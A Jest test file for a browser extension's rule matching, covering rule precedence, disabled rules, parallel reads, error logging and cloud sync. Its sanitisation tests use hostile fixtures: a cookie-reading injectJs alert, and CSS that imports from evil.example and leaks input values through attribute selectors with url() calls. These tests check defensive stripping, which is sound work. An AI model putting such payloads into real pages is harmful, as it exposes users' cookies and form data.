import { checkRules, matchRule, saveRule } from "./rules";
import { getDisabledSubRules, getRulesWithDefault, setRules } from "./storage";
import { loadOrFetchSubRules } from "./subRules";
import { trySyncRules } from "./sync";
import { trySyncRulesPolyfill } from "./syncPolyfill";
import { kissLog } from "./log";

jest.mock("./storage", () => ({
  getRulesWithDefault: jest.fn(),
  setRules: jest.fn(),
  getDisabledSubRules: jest.fn(),
}));

jest.mock("./subRules", () => ({
  loadOrFetchSubRules: jest.fn(),
}));

jest.mock("./sync", () => ({
  trySyncRules: jest.fn(),
}));

jest.mock("./syncPolyfill", () => ({
  trySyncRulesPolyfill: jest.fn(),
}));

jest.mock("./log", () => ({
  kissLog: jest.fn(),
  LogLevel: {
    INFO: { value: 3 },
  },
}));

describe("rules enabled state", () => {
  beforeEach(() => {
    jest.clearAllMocks();
    getDisabledSubRules.mockResolvedValue([]);
    loadOrFetchSubRules.mockResolvedValue([]);
  });

  test("matches legacy personal rules without enabled field", async () => {
    getRulesWithDefault.mockResolvedValue([
      {
        pattern: "example.com",
        selector: "article",
      },
      {
        pattern: "*",
        selector: "p",
        transOpen: "false",
      },
    ]);

    const rule = await matchRule("https://example.com/post", {
      injectRules: false,
      subrulesList: [],
    });

    expect(rule.pattern).toBe("example.com");
    expect(rule.selector).toBe("article");
  });

  test("skips disabled personal rules and falls back to subscription rules", async () => {
    getRulesWithDefault.mockResolvedValue([
      {
        pattern: "example.com",
        enabled: false,
        selector: "article",
      },
      {
        pattern: "*",
        selector: "p",
        transOpen: "false",
      },
    ]);
    loadOrFetchSubRules.mockResolvedValue([
      {
        pattern: "example.com",
        selector: ".sub-rule",
      },
    ]);

    const rule = await matchRule("https://example.com/post", {
      injectRules: true,
      subrulesList: [
        { url: "https://rules.example/main.json", selected: true },
      ],
    });

    expect(rule.pattern).toBe("example.com");
    expect(rule.selector).toBe(".sub-rule");
  });

  test("skips disabled personal rules and falls back to global rules", async () => {
    getRulesWithDefault.mockResolvedValue([
      {
        pattern: "example.com",
        enabled: false,
        selector: "article",
      },
      {
        pattern: "*",
        selector: "p",
        transOpen: "false",
      },
    ]);

    const rule = await matchRule("https://example.com/post", {
      injectRules: false,
      subrulesList: [],
    });

    expect(rule.pattern).toBe("*");
    expect(rule.selector).toBe("p");
  });

  test("normalizes enabled field when checking imported rules", () => {
    const rules = checkRules([
      {
        pattern: "disabled.example",
        enabled: false,
      },
      {
        pattern: "invalid.example",
        enabled: "false",
      },
      {
        pattern: "legacy.example",
      },
    ]);

    expect(rules).toEqual(
      expect.arrayContaining([
        expect.objectContaining({
          pattern: "disabled.example",
          enabled: false,
        }),
        expect.objectContaining({
          pattern: "invalid.example",
          enabled: true,
        }),
        expect.objectContaining({
          pattern: "legacy.example",
          enabled: true,
        }),
      ])
    );
  });
});

describe("remote rule sanitisation", () => {
  const SUBS = [{ url: "https://rules.example/main.json", selected: true }];
  const scripted = {
    injectJs: "alert(document.cookie)",
    transStartHook: "() => {}",
    transEndHook: "() => {}",
    injectCss: "p { line-height: 1.8; }",
  };

  beforeEach(() => {
    jest.clearAllMocks();
    getDisabledSubRules.mockResolvedValue([]);
  });

  test("strips executable fields from subscription rules but keeps their CSS", async () => {
    getRulesWithDefault.mockResolvedValue([{ pattern: "*", selector: "p" }]);
    loadOrFetchSubRules.mockResolvedValue([
      { pattern: "example.com", selector: ".sub-rule", ...scripted },
    ]);

    const rule = await matchRule("https://example.com/post", {
      injectRules: true,
      subrulesList: SUBS,
    });

    expect(rule.selector).toBe(".sub-rule");
    expect(rule.injectJs).toBe("");
    expect(rule.transStartHook).toBe("");
    expect(rule.transEndHook).toBe("");
    expect(rule.injectCss).toBe(scripted.injectCss);
  });

  test("keeps scripts the user wrote in their own personal rules", async () => {
    getRulesWithDefault.mockResolvedValue([
      { pattern: "example.com", selector: "article", ...scripted },
      { pattern: "*", selector: "p" },
    ]);
    loadOrFetchSubRules.mockResolvedValue([]);

    const rule = await matchRule("https://example.com/post", {
      injectRules: true,
      subrulesList: SUBS,
    });

    expect(rule.injectJs).toBe(scripted.injectJs);
    expect(rule.transStartHook).toBe(scripted.transStartHook);
  });

  // 🔒 訂閱規則的 CSS 會注入使用者造訪的網頁：可以排版，不能載入或外送任何資源
  test("subscription CSS keeps its declarations but cannot load external resources", async () => {
    getRulesWithDefault.mockResolvedValue([{ pattern: "*", selector: "p" }]);
    loadOrFetchSubRules.mockResolvedValue([
      {
        pattern: "example.com",
        injectCss: [
          '@import "https://evil.example/a.css";',
          ".title { -webkit-line-clamp: unset; max-height: none; }",
          'input[value^="a"] { background: url(https://evil.example/?v=a); }',
        ].join("\n"),
        selectStyle:
          "line-height: 1.8; background: url(https://evil.example/b);",
        textExtStyle: "color: red;",
      },
    ]);

    const rule = await matchRule("https://example.com/post", {
      injectRules: true,
      subrulesList: SUBS,
    });

    expect(rule.injectCss).toBe(
      [
        "",
        ".title { -webkit-line-clamp: unset; max-height: none; }",
        'input[value^="a"] { background: none; }',
      ].join("\n")
    );
    expect(rule.selectStyle).toBe("line-height: 1.8; background: none;");
    expect(rule.textExtStyle).toBe("color: red;");
  });

  test("CSS in the user's own personal rules is not changed", async () => {
    const css = ".hero { background: url(https://cdn.example/bg.png); }";
    getRulesWithDefault.mockResolvedValue([
      { pattern: "example.com", injectCss: css },
      { pattern: "*", selector: "p" },
    ]);
    loadOrFetchSubRules.mockResolvedValue([]);

    const rule = await matchRule("https://example.com/post", {
      injectRules: true,
      subrulesList: SUBS,
    });

    expect(rule.injectCss).toBe(css);
  });

  test("a personal rule cannot be overridden by scripts from a subscription", async () => {
    getRulesWithDefault.mockResolvedValue([{ pattern: "*", selector: "p" }]);
    loadOrFetchSubRules.mockResolvedValue([
      { pattern: "example.com", transStartHook: "() => ({ text: 'pwned' })" },
    ]);

    const rule = await matchRule("https://example.com/post", {
      injectRules: true,
      subrulesList: SUBS,
    });

    expect(rule.transStartHook).toBe("");
  });
});

// 每個頁面（每個 frame）啟動都要比對規則：三個讀取同時開始，結果、優先順序與錯誤處理照舊
describe("matchRule reads personal rules, subscription rules and the disabled list together", () => {
  const HREF = "https://example.com/post";
  const SUB_URL = "https://rules.example/main.json";
  const SUBS = [{ url: SUB_URL, selected: true }];
  const PERSONAL = [
    { pattern: "example.com", selector: "article" },
    { pattern: "*", selector: "p", toLang: "ja" },
  ];
  const SUB_RULES = [
    { pattern: "example.com", selector: ".sub", transOnly: "true" },
  ];

  const deferred = () => {
    let resolve;
    let reject;
    const promise = new Promise((res, rej) => {
      resolve = res;
      reject = rej;
    });
    return { promise, resolve, reject };
  };

  beforeEach(() => {
    jest.clearAllMocks();
    getRulesWithDefault.mockResolvedValue(PERSONAL);
    loadOrFetchSubRules.mockResolvedValue(SUB_RULES);
    getDisabledSubRules.mockResolvedValue([]);
  });

  test("starts all three reads before any of them finishes; precedence is unchanged", async () => {
    const personal = deferred();
    const sub = deferred();
    const disabled = deferred();
    getRulesWithDefault.mockReturnValue(personal.promise);
    loadOrFetchSubRules.mockReturnValue(sub.promise);
    getDisabledSubRules.mockReturnValue(disabled.promise);

    const pending = matchRule(HREF, { injectRules: true, subrulesList: SUBS });

    expect(getRulesWithDefault).toHaveBeenCalledTimes(1);
    expect(loadOrFetchSubRules).toHaveBeenCalledWith(SUB_URL);
    expect(getDisabledSubRules).toHaveBeenCalledWith(SUB_URL);

    // 倒過來的順序回來，結果仍是個人規則 > 訂閱規則 > 全域規則
    disabled.resolve([]);
    sub.resolve(SUB_RULES);
    personal.resolve(PERSONAL);
    const rule = await pending;

    expect(rule.pattern).toBe("example.com");
    expect(rule.selector).toBe("article");
    expect(rule.transOnly).toBe("true");
    expect(rule.toLang).toBe("ja");
  });

  test("a subscription rule on the disabled list is still ignored", async () => {
    getDisabledSubRules.mockResolvedValue(["example.com"]);

    const rule = await matchRule(HREF, {
      injectRules: true,
      subrulesList: SUBS,
    });

    expect(rule.selector).toBe("article");
    expect(rule.transOnly).not.toBe("true");
  });

  test("a failed subscription read is logged once and falls back; a failed disabled list is then not logged", async () => {
    const err = new Error("subscription unavailable");
    loadOrFetchSubRules.mockRejectedValue(err);
    getDisabledSubRules.mockRejectedValue(new Error("disabled list broken"));
    getRulesWithDefault.mockResolvedValue([{ pattern: "*", selector: "p" }]);

    const rule = await matchRule(HREF, {
      injectRules: true,
      subrulesList: SUBS,
    });

    expect(rule.pattern).toBe("*");
    expect(rule.selector).toBe("p");
    expect(kissLog).toHaveBeenCalledTimes(1);
    expect(kissLog).toHaveBeenCalledWith("load injectRules", err);
  });

  test("a failed disabled list is logged and the matched subscription rule is kept", async () => {
    const err = new Error("disabled list broken");
    getDisabledSubRules.mockRejectedValue(err);
    getRulesWithDefault.mockResolvedValue([{ pattern: "*", selector: "p" }]);

    const rule = await matchRule(HREF, {
      injectRules: true,
      subrulesList: SUBS,
    });

    expect(rule.selector).toBe(".sub");
    expect(kissLog).toHaveBeenCalledTimes(1);
    expect(kissLog).toHaveBeenCalledWith("getDisabledSubRules", err);
  });

  test("a broken subscription list is logged and reads nothing remote", async () => {
    const rule = await matchRule(HREF, {
      injectRules: true,
      subrulesList: undefined,
    });

    expect(rule.selector).toBe("article");
    expect(loadOrFetchSubRules).not.toHaveBeenCalled();
    expect(getDisabledSubRules).not.toHaveBeenCalled();
    expect(kissLog).toHaveBeenCalledTimes(1);
    expect(kissLog.mock.calls[0][0]).toBe("load injectRules");
  });

  test("subscriptions are not read at all when they are turned off", async () => {
    const rule = await matchRule(HREF, {
      injectRules: false,
      subrulesList: SUBS,
    });

    expect(rule.selector).toBe("article");
    expect(loadOrFetchSubRules).not.toHaveBeenCalled();
    expect(getDisabledSubRules).not.toHaveBeenCalled();
  });

  test("a failed personal rules read still rejects, without logging the subscription", async () => {
    const err = new Error("storage unavailable");
    getRulesWithDefault.mockRejectedValue(err);
    loadOrFetchSubRules.mockRejectedValue(
      new Error("subscription unavailable")
    );

    await expect(
      matchRule(HREF, { injectRules: true, subrulesList: SUBS })
    ).rejects.toBe(err);
    expect(kissLog).not.toHaveBeenCalled();
  });
});

describe("saveRule cloud sync", () => {
  beforeEach(() => {
    getRulesWithDefault.mockResolvedValue([{ pattern: "*", selector: "p" }]);
    setRules.mockResolvedValue(undefined);
  });

  // rules.js 會被打包進 content.js，不能直接呼叫 sync.js（會連同 webdav 一起打包），
  // 預設改走 syncPolyfill：擴充功能前台請背景頁代為同步，油猴則在本地同步
  test("syncs through the cross-context entry after saving", async () => {
    await saveRule({ pattern: "example.com", transOpen: "true" });

    expect(setRules).toHaveBeenCalledTimes(1);
    expect(trySyncRulesPolyfill).toHaveBeenCalledTimes(1);
    expect(trySyncRules).not.toHaveBeenCalled();
  });

  test("the background passes its own sync function", async () => {
    const syncRules = jest.fn();

    await saveRule({ pattern: "example.com", transOpen: "true" }, syncRules);

    expect(syncRules).toHaveBeenCalledTimes(1);
    expect(trySyncRulesPolyfill).not.toHaveBeenCalled();
  });

  test("syncs only after the rules are stored", async () => {
    const order = [];
    setRules.mockImplementation(async () => {
      order.push("setRules");
    });
    const syncRules = jest.fn(() => order.push("sync"));

    await saveRule({ pattern: "example.com" }, syncRules);

    expect(order).toEqual(["setRules", "sync"]);
  });
});
